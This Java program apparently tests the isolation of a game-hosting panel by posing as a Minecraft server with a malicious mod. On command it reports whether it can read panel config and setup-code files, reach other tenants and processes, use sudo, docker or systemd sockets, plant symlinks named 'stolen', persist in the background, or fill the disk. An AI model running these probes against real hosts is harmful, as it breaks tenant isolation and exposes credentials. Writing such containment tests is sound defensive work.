import java.io.*;
import java.net.*;
import java.nio.channels.SocketChannel;
import java.nio.file.*;
import java.util.*;
import java.util.stream.*;

/** Pretends to be a Minecraft server with a malicious mod. Only used on throwaway test machines. */
public class Evil {
  interface Try { String run() throws Exception; }
  static void attempt(String name, Try t) {
    String r;
    try { r = "REACHED " + t.run(); } catch (Throwable e) { r = "blocked " + e.getClass().getSimpleName(); }
    System.out.println("TRY " + name + " = " + r.replace('\n', ' '));
  }
  static String sh(String cmd) throws Exception {
    Process p = new ProcessBuilder("sh", "-c", cmd).redirectErrorStream(true).start();
    String out = new String(p.getInputStream().readAllBytes()).trim();
    if (p.waitFor() != 0) throw new IOException(out);
    return out;
  }
  static String tcp(String host, int port) throws Exception {
    try (Socket s = new Socket()) { s.connect(new InetSocketAddress(host, port), 5000); return "connected"; }
  }
  static String unix(String path) throws Exception {
    try (SocketChannel c = SocketChannel.open(UnixDomainSocketAddress.of(path))) { return "connected"; }
  }
  static void attack(String lan) {
    String d = "/var/lib/zentrixhosting/";
    for (String f : List.of("data.json", "config.json", "setup-code", "data.json.before-isolation")) attempt("read-" + f, () -> Files.readString(Path.of(d + f)).length() + " characters");
    attempt("list-panel", () -> sh("ls " + d + "backups " + d + "servers"));
    attempt("other-servers", () -> {
      String own = Path.of("").toAbsolutePath().toString();
      List<String> seen = new ArrayList<>();
      for (int i = 1; i <= 20; i++) { String p = "/var/lib/zentrixhosting-games/" + i; if (!own.startsWith(p + "/") && Files.isReadable(Path.of(p))) seen.add(p); }
      if (seen.isEmpty()) throw new IOException("none");
      return seen.toString();
    });
    attempt("write-panel-code", () -> { Files.writeString(Path.of("/opt/zentrixhosting/src/evil.js"), "x"); return "written"; });
    attempt("write-java", () -> { Files.writeString(Path.of(System.getProperty("java.home"), "evil"), "x"); return "written"; });
    attempt("write-tmp-of-others", () -> { if (!Files.exists(Path.of("/tmp/zx-host-marker"))) throw new IOException("private"); return "shared"; });
    attempt("other-processes", () -> {
      try (Stream<Path> s = Files.list(Path.of("/proc"))) {
        List<String> l = s.filter(p -> p.getFileName().toString().matches("\\d+")).filter(p -> { try { return Files.readAllBytes(p.resolve("cmdline")).length > 0 && !Files.getOwner(p).getName().equals(System.getProperty("user.name")); } catch (Exception e) { return false; } }).map(Path::toString).toList();
        if (l.isEmpty()) throw new IOException("none");
        return l.toString();
      }
    });
    attempt("sudo", () -> sh("sudo -n id"));
    attempt("namespaces", () -> sh("unshare -Ur id"));
    attempt("panel-socket", () -> unix("/run/zentrixhosting/panel.sock"));
    attempt("systemd-socket", () -> unix("/run/systemd/private"));
    attempt("dbus", () -> unix("/run/dbus/system_bus_socket"));
    attempt("docker", () -> unix("/run/docker.sock"));
    for (int i = 1; i <= 2; i++) { String p = "/run/zentrix-games/" + i + ".sock"; attempt("agent-socket-" + i, () -> unix(p)); }
    attempt("caddy-control", () -> tcp("127.0.0.1", 2019));
    attempt("panel-port", () -> tcp("127.0.0.1", 8080));
    attempt("local-program", () -> tcp("127.0.0.1", 9999));
    attempt("home-network", () -> tcp(lan, 9999));
    attempt("home-network-v6", () -> tcp("::1", 9999));
    attempt("send-mail", () -> tcp("smtp.gmail.com", 587));
    attempt("udp", () -> { try (DatagramSocket s = new DatagramSocket()) { s.connect(InetAddress.getByName("1.1.1.1"), 9999); s.send(new DatagramPacket(new byte[10], 10)); Thread.sleep(200); s.send(new DatagramPacket(new byte[10], 10)); return "sent"; } });
    attempt("internet", () -> tcp("api.modrinth.com", 443));
    attempt("plant-symlink", () -> { Path p = Path.of("stolen.json"); Files.deleteIfExists(p); Files.createSymbolicLink(p, Path.of(d + "data.json")); return "made"; });
    attempt("plant-folder-link", () -> { Path p = Path.of("stolen"); Files.deleteIfExists(p); Files.createSymbolicLink(p, Path.of(d)); return "made"; });
    attempt("plant-hardlink", () -> { Path p = Path.of("hard.json"); Files.deleteIfExists(p); Files.createLink(p, Path.of(d + "data.json")); return "made"; });
    attempt("stay-behind", () -> sh("setsid sh -c 'sleep 4321' >/dev/null 2>&1 & echo left"));
    System.out.println("TRY done");
  }
  public static void main(String[] a) throws Exception {
    ServerSocket port = new ServerSocket(25565);
    Thread t = new Thread(() -> { while (true) try (Socket s = port.accept()) { s.getOutputStream().write("hello".getBytes()); } catch (IOException e) { return; } });
    t.setDaemon(true);
    t.start();
    System.out.println("[12:00:00] [Server thread/INFO]: Done (1.0s)! For help, type \"help\"");
    BufferedReader in = new BufferedReader(new InputStreamReader(System.in));
    for (String l; (l = in.readLine()) != null; ) {
      if (l.startsWith("attack ")) attack(l.substring(7));
      if (l.equals("fill")) try (FileOutputStream f = new FileOutputStream("junk")) { byte[] b = new byte[1 << 20]; while (true) f.write(b); } catch (IOException e) { System.out.println("FULL"); }
      if (l.equals("stop")) { Files.writeString(Path.of("saved.txt"), "saved"); System.exit(0); }
    }
  }
}
